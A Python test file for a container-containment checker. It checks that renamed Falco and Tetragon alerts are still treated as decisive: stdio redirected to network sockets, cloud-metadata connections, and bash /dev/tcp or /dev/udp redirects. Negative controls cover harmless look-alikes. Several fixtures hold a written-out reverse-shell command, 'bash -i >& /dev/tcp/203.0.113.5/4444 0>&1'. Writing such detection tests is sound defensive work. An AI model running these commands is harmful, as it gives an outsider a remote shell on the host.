"""A network redirect recorded by its fields is not a quiet note and not a script (G570).

Falco ships "Redirect STDOUT/STDIN to Network Connection in Container" and "Contact cloud metadata service from
container" at Notice. Copied under another name, those rules were read as notes: the only field reading below
Warning was an interactive shell (G551), and a shell with no terminal is a script. The same is true of a Tetragon
``process_exec`` whose command line redirects through bash's ``/dev/tcp`` or ``/dev/udp``: an ordinary image is
allowed a shell, so the exec was listed and the workload stayed contained.

The harmless twin of each stays a note. A dup onto a file, a dup onto a high fd, a connect to an ordinary address,
a shell that does not redirect, and a non-shell whose arguments merely contain the same characters do not decide.
"""

from __future__ import annotations

from typing import Any

from tests.test_containment_process_drift import _docs, _exec, _kinds
from tests.test_containment_process_drift import _run as _processes
from tests.test_containment_process_drift import _web as _workload
from tests.test_containment_sensors import _falco, _run, _web

Doc = dict[str, Any]


def _notice(rule: str, **fields: Any) -> Doc:
    event = _falco("Notice", rule=rule)
    event["output_fields"] |= fields
    return event


def test_a_renamed_stdio_redirect_at_notice_is_not_a_pass() -> None:
    event = _notice(
        "ops: stream copy",
        **{"evt.type": "dup", "fd.type": "ipv4", "evt.rawres": 1, "proc.tty": 0},
    )
    web = _web(_run([event]))
    assert web["objectives"]["RC-1"] == "undetermined"
    assert web["verdict"] != "contained"


def test_the_reason_names_the_socket() -> None:
    event = _notice("ops: stream copy", **{"evt.type": "dup2", "fd.type": "ipv6", "evt.rawres": "0"})
    reasons = " ".join(_web(_run([event]))["reasons"])
    assert "ops: stream copy" in reasons and "network socket" in reasons
    (alert,) = [a for a in _run([event])["sensors"]["alerts"] if a["rule"] == "ops: stream copy"]
    assert alert["stock"] is False


def test_the_negative_control_a_dup_onto_a_file_stays_a_note() -> None:
    event = _notice("ops: stream copy", **{"evt.type": "dup", "fd.type": "file", "evt.rawres": 1})
    assert _web(_run([event]))["verdict"] == "contained"


def test_the_negative_control_a_dup_onto_a_high_fd_stays_a_note() -> None:
    event = _notice("ops: stream copy", **{"evt.type": "dup", "fd.type": "ipv4", "evt.rawres": 7})
    assert _web(_run([event]))["verdict"] == "contained"


def test_a_renamed_metadata_connect_at_notice_is_not_a_pass() -> None:
    event = _notice("ops: link local", **{"evt.type": "connect", "fd.sip": "169.254.169.254"})
    web = _web(_run([event]))
    assert web["objectives"]["RC-4"] == "undetermined"
    assert web["verdict"] != "contained"


def test_the_negative_control_a_connect_to_an_ordinary_address_stays_a_note() -> None:
    event = _notice("ops: link local", **{"evt.type": "connect", "fd.sip": "10.1.2.3"})
    assert _web(_run([event]))["verdict"] == "contained"


def test_the_negative_control_metadata_from_the_host_is_not_a_pods() -> None:
    event = _notice("ops: link local", **{"evt.type": "connect", "fd.sip": "169.254.169.254", "container.id": "host"})
    assert _web(_run([event]))["verdict"] == "contained"


def test_a_shell_command_line_through_dev_tcp_is_not_a_script() -> None:
    event = _notice(
        "ops: shell audit",
        **{
            "evt.type": "execve",
            "proc.name": "bash",
            "proc.exepath": "/bin/bash",
            "proc.tty": 0,
            "proc.cmdline": "bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'",
        },
    )
    web = _web(_run([event]))
    assert web["objectives"]["RC-1"] == "undetermined"
    assert "/dev/tcp/" in " ".join(web["reasons"])


def test_the_negative_control_a_shell_that_only_mentions_the_words_stays_a_note() -> None:
    """``/dev/tcp`` with no following slash is not bash's redirection form, and a non-shell is not bash."""
    words = _notice(
        "ops: shell audit",
        **{
            "evt.type": "execve",
            "proc.name": "bash",
            "proc.exepath": "/bin/bash",
            "proc.tty": 0,
            "proc.cmdline": "bash -c 'echo /dev/tcp is a word'",
        },
    )
    other = _notice(
        "ops: shell audit",
        **{
            "evt.type": "execve",
            "proc.name": "curl",
            "proc.exepath": "/usr/bin/curl",
            "proc.tty": 0,
            "proc.cmdline": "curl http://203.0.113.5/dev/tcp/1",
        },
    )
    assert _web(_run([words]))["verdict"] == "contained"
    assert _web(_run([other]))["verdict"] == "contained"


def test_dev_tcp_in_an_ordinary_container_decides() -> None:
    report = _processes(
        [_exec("/bin/bash", args="-c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'")],
        _docs("example.invalid/app:1"),
    )
    assert _kinds(report, deciding=True) == ["network-redirect"]
    assert _workload(report)["verdict"] != "contained"


def test_the_same_shell_without_the_redirect_changes_nothing() -> None:
    report = _processes([_exec("/bin/bash", args="-c 'echo ok'")], _docs("example.invalid/app:1"))
    assert _kinds(report, deciding=True) == []
    assert _workload(report)["verdict"] == "contained"


def test_dev_udp_decides_the_same_way() -> None:
    report = _processes(
        [_exec("/usr/bin/sh", args="-c '/dev/udp/203.0.113.5/53'")],
        _docs("example.invalid/app:1"),
    )
    assert "network-redirect" in _kinds(report, deciding=True)


def test_a_non_shell_whose_arguments_contain_the_path_does_not() -> None:
    report = _processes(
        [_exec("/usr/bin/curl", args="http://203.0.113.5/dev/tcp/1")],
        _docs("example.invalid/app:1"),
    )
    assert _kinds(report, deciding=True) == []
    assert _workload(report)["verdict"] == "contained"
